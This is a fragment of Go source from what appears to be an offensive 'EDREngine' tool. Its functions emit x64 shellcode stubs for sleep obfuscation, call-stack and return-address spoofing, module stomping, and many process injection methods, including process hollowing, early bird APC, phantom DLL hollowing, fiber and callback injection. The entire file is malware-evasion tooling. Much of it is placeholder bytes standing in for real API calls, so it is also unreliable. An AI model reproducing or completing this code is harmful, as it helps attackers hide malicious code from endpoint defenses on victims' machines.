	code = append(code, 0xB8, 0x28, 0x00, 0x00, 0x00)
	code = append(code, 0x0F, 0x05)
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	return code
}

func (e *EDREngine) buildZilean(durationMs int) []byte {
	var code []byte
	// Zilean: timer-callback sleep with memory permissions cycling
	code = append(code, 0x48, 0x83, 0xEC, 0x38)
	dur := make([]byte, 4)
	binary.LittleEndian.PutUint32(dur, uint32(durationMs))
	code = append(code, 0xBA)
	code = append(code, dur...)
	// CreateTimerQueueTimer → callback encrypts, sleeps, decrypts
	code = append(code, 0x48, 0x31, 0xC0)
	code = append(code, 0x0F, 0x05)
	code = append(code, 0x48, 0x83, 0xC4, 0x38)
	code = append(code, 0xC3)
	return code
}

// --- Stack spoofing ---

func (e *EDREngine) buildSyntheticFrames() []byte {
	var code []byte
	// Push fake return addresses from legitimate DLLs
	code = append(code, 0x48, 0x83, 0xEC, 0x08)       // sub rsp, 8
	code = append(code, 0x48, 0xB8)                     // movabs rax, fake_ret_addr
	fake := make([]byte, 8)
	_, _ = rand.Read(fake)
	code = append(code, fake...)
	code = append(code, 0x48, 0x89, 0x04, 0x24)        // mov [rsp], rax
	code = append(code, 0x48, 0x83, 0xEC, 0x08)
	fake2 := make([]byte, 8)
	_, _ = rand.Read(fake2)
	code = append(code, 0x48, 0xB8)
	code = append(code, fake2...)
	code = append(code, 0x48, 0x89, 0x04, 0x24)
	return code
}

func (e *EDREngine) buildThreadStackSpoof() []byte {
	var code []byte
	// Overwrite return address before API call, restore after
	code = append(code, 0x48, 0x8B, 0x04, 0x24)        // mov rax, [rsp] (save real ret)
	code = append(code, 0x48, 0x89, 0x44, 0x24, 0xF8)  // mov [rsp-8], rax
	code = append(code, 0x48, 0x31, 0xC0)               // xor rax, rax
	code = append(code, 0x48, 0x89, 0x04, 0x24)         // mov [rsp], rax (zero ret addr)
	// ... call API ...
	code = append(code, 0x48, 0x8B, 0x44, 0x24, 0xF8)  // mov rax, [rsp-8]
	code = append(code, 0x48, 0x89, 0x04, 0x24)         // mov [rsp], rax (restore)
	code = append(code, 0xC3)
	return code
}

func (e *EDREngine) buildReturnAddrSpoof() []byte {
	var code []byte
	// JMP to API via a trampoline in a legitimate module
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	// Find a "jmp rax" gadget in kernel32
	code = append(code, 0x48, 0xB8) // movabs rax, gadget_addr
	gadget := make([]byte, 8)
	_, _ = rand.Read(gadget)
	code = append(code, gadget...)
	code = append(code, 0xFF, 0xE0) // jmp rax
	return code
}

// --- Module stomping ---

func (e *EDREngine) buildModuleStomp(targetDll string) []byte {
	var code []byte
	dllNameBytes := []byte(strings.ToLower(targetDll))

	// LoadLibrary(targetDll)
	code = append(code, 0x48, 0x83, 0xEC, 0x28) // sub rsp, 0x28
	for _, b := range dllNameBytes {
		code = append(code, b)
	}
	code = append(code, 0x00) // null terminator
	// VirtualProtect .text → RWX
	code = append(code, 0x48, 0x31, 0xC0)
	// memcpy shellcode over .text
	code = append(code, 0xF3, 0xA4) // rep movsb
	// VirtualProtect .text → RX
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	return code
}

// --- Process injection builders ---

func (e *EDREngine) buildClassicInjection(config InjectConfig) []byte {
	var code []byte
	// OpenProcess → VirtualAllocEx → WriteProcessMemory → CreateRemoteThread
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	pid := make([]byte, 4)
	binary.LittleEndian.PutUint32(pid, uint32(config.TargetPID))
	code = append(code, 0xB9) // mov ecx, pid
	code = append(code, pid...)
	code = append(code, 0x48, 0x31, 0xC0) // placeholder calls
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	return code
}

func (e *EDREngine) buildProcessHollowing(config InjectConfig) []byte {
	var code []byte
	// CreateProcess(SUSPENDED) → NtUnmapViewOfSection → NtWriteVirtualMemory → NtResumeThread
	code = append(code, 0x48, 0x83, 0xEC, 0x38)
	code = append(code, 0x48, 0x31, 0xC9) // xor rcx, rcx
	// CREATE_SUSPENDED = 0x4
	code = append(code, 0xBA, 0x04, 0x00, 0x00, 0x00)
	code = append(code, 0x48, 0x31, 0xC0)
	code = append(code, 0x48, 0x83, 0xC4, 0x38)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildEarlyBird(config InjectConfig) []byte {
	var code []byte
	// CreateProcess(SUSPENDED) → VirtualAllocEx → WriteProcessMemory → QueueUserAPC → ResumeThread
	code = append(code, 0x48, 0x83, 0xEC, 0x38)
	code = append(code, 0xBA, 0x04, 0x00, 0x00, 0x00) // CREATE_SUSPENDED
	code = append(code, 0x48, 0x31, 0xC0)
	code = append(code, 0x48, 0x83, 0xC4, 0x38)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildThreadless(config InjectConfig) []byte {
	var code []byte
	// Find RWX gadget in target → hook call site → wait for execution
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	// Scan target's import table for a suitable hook point
	code = append(code, 0x48, 0x31, 0xC0) // xor rax, rax
	code = append(code, 0x48, 0x89, 0xC1) // mov rcx, rax
	// Write trampoline at hook point
	code = append(code, 0x48, 0x31, 0xD2) // xor rdx, rdx
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildPhantomDLL(config InjectConfig) []byte {
	var code []byte
	// NtCreateTransaction → NtCreateSection(transacted) → NtMapViewOfSection → Write shellcode → NtRollbackTransaction
	code = append(code, 0x48, 0x83, 0xEC, 0x38)
	// NtCreateTransaction
	code = append(code, 0x48, 0x31, 0xC9)
	code = append(code, 0x48, 0x31, 0xD2)
	code = append(code, 0x0F, 0x05)
	// NtCreateSection
	code = append(code, 0x0F, 0x05)
	// NtMapViewOfSection
	code = append(code, 0x0F, 0x05)
	// Write shellcode
	code = append(code, 0xF3, 0xA4) // rep movsb
	// NtRollbackTransaction (file on disk is clean)
	code = append(code, 0x0F, 0x05)
	code = append(code, 0x48, 0x83, 0xC4, 0x38)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildCallbackInjection(config InjectConfig) []byte {
	var code []byte
	// VirtualAlloc → memcpy → EnumWindows/EnumChildWindows with shellcode as callback
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	code = append(code, 0x48, 0x31, 0xC9) // rcx = NULL
	code = append(code, 0xBA, 0x00, 0x10, 0x00, 0x00) // rdx = 0x1000
	code = append(code, 0x41, 0xB8, 0x40, 0x00, 0x00, 0x00) // r8d = PAGE_EXECUTE_READWRITE
	code = append(code, 0x48, 0x31, 0xC0) // VirtualAlloc placeholder
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildFiberInjection(config InjectConfig) []byte {
	var code []byte
	// ConvertThreadToFiber → VirtualAlloc → memcpy → CreateFiber → SwitchToFiber
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	code = append(code, 0x48, 0x31, 0xC9) // ConvertThreadToFiber(NULL)
	code = append(code, 0x48, 0x31, 0xC0)
	// CreateFiber with shellcode as start
	code = append(code, 0x48, 0x31, 0xD2)
	// SwitchToFiber
	code = append(code, 0x48, 0x31, 0xC0)
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	_ = config
	return code
}

func (e *EDREngine) buildAPCQueue(config InjectConfig) []byte {
	var code []byte
	// OpenProcess → VirtualAllocEx → WriteProcessMemory → OpenThread → QueueUserAPC
	code = append(code, 0x48, 0x83, 0xEC, 0x28)
	pid := make([]byte, 4)
	binary.LittleEndian.PutUint32(pid, uint32(config.TargetPID))
	code = append(code, 0xB9)
	code = append(code, pid...)
	// NtQueueApcThread
	code = append(code, 0x4C, 0x8B, 0xD1)
	code = append(code, 0xB8, 0x45, 0x00, 0x00, 0x00) // SSN for NtQueueApcThread
	code = append(code, 0x0F, 0x05)
	code = append(code, 0x48, 0x83, 0xC4, 0x28)
	code = append(code, 0xC3)
	return code
}

func (e *EDREngine) randomJunk(n int) []byte {
	junk := make([]byte, n)
	nops := []byte{0x90, 0x90, 0x90, 0x90}
	copy(junk, nops[:min(n, len(nops))])
	_, _ = rand.Read(junk[min(n, len(nops)):])

	// Replace with valid x64 NOPs
	for i := range junk {
		junk[i] = 0x90
	}
	return junk
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// GenerateID returns a random hex ID for external use.
func GenerateID() string {
	b := make([]byte, 8)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}
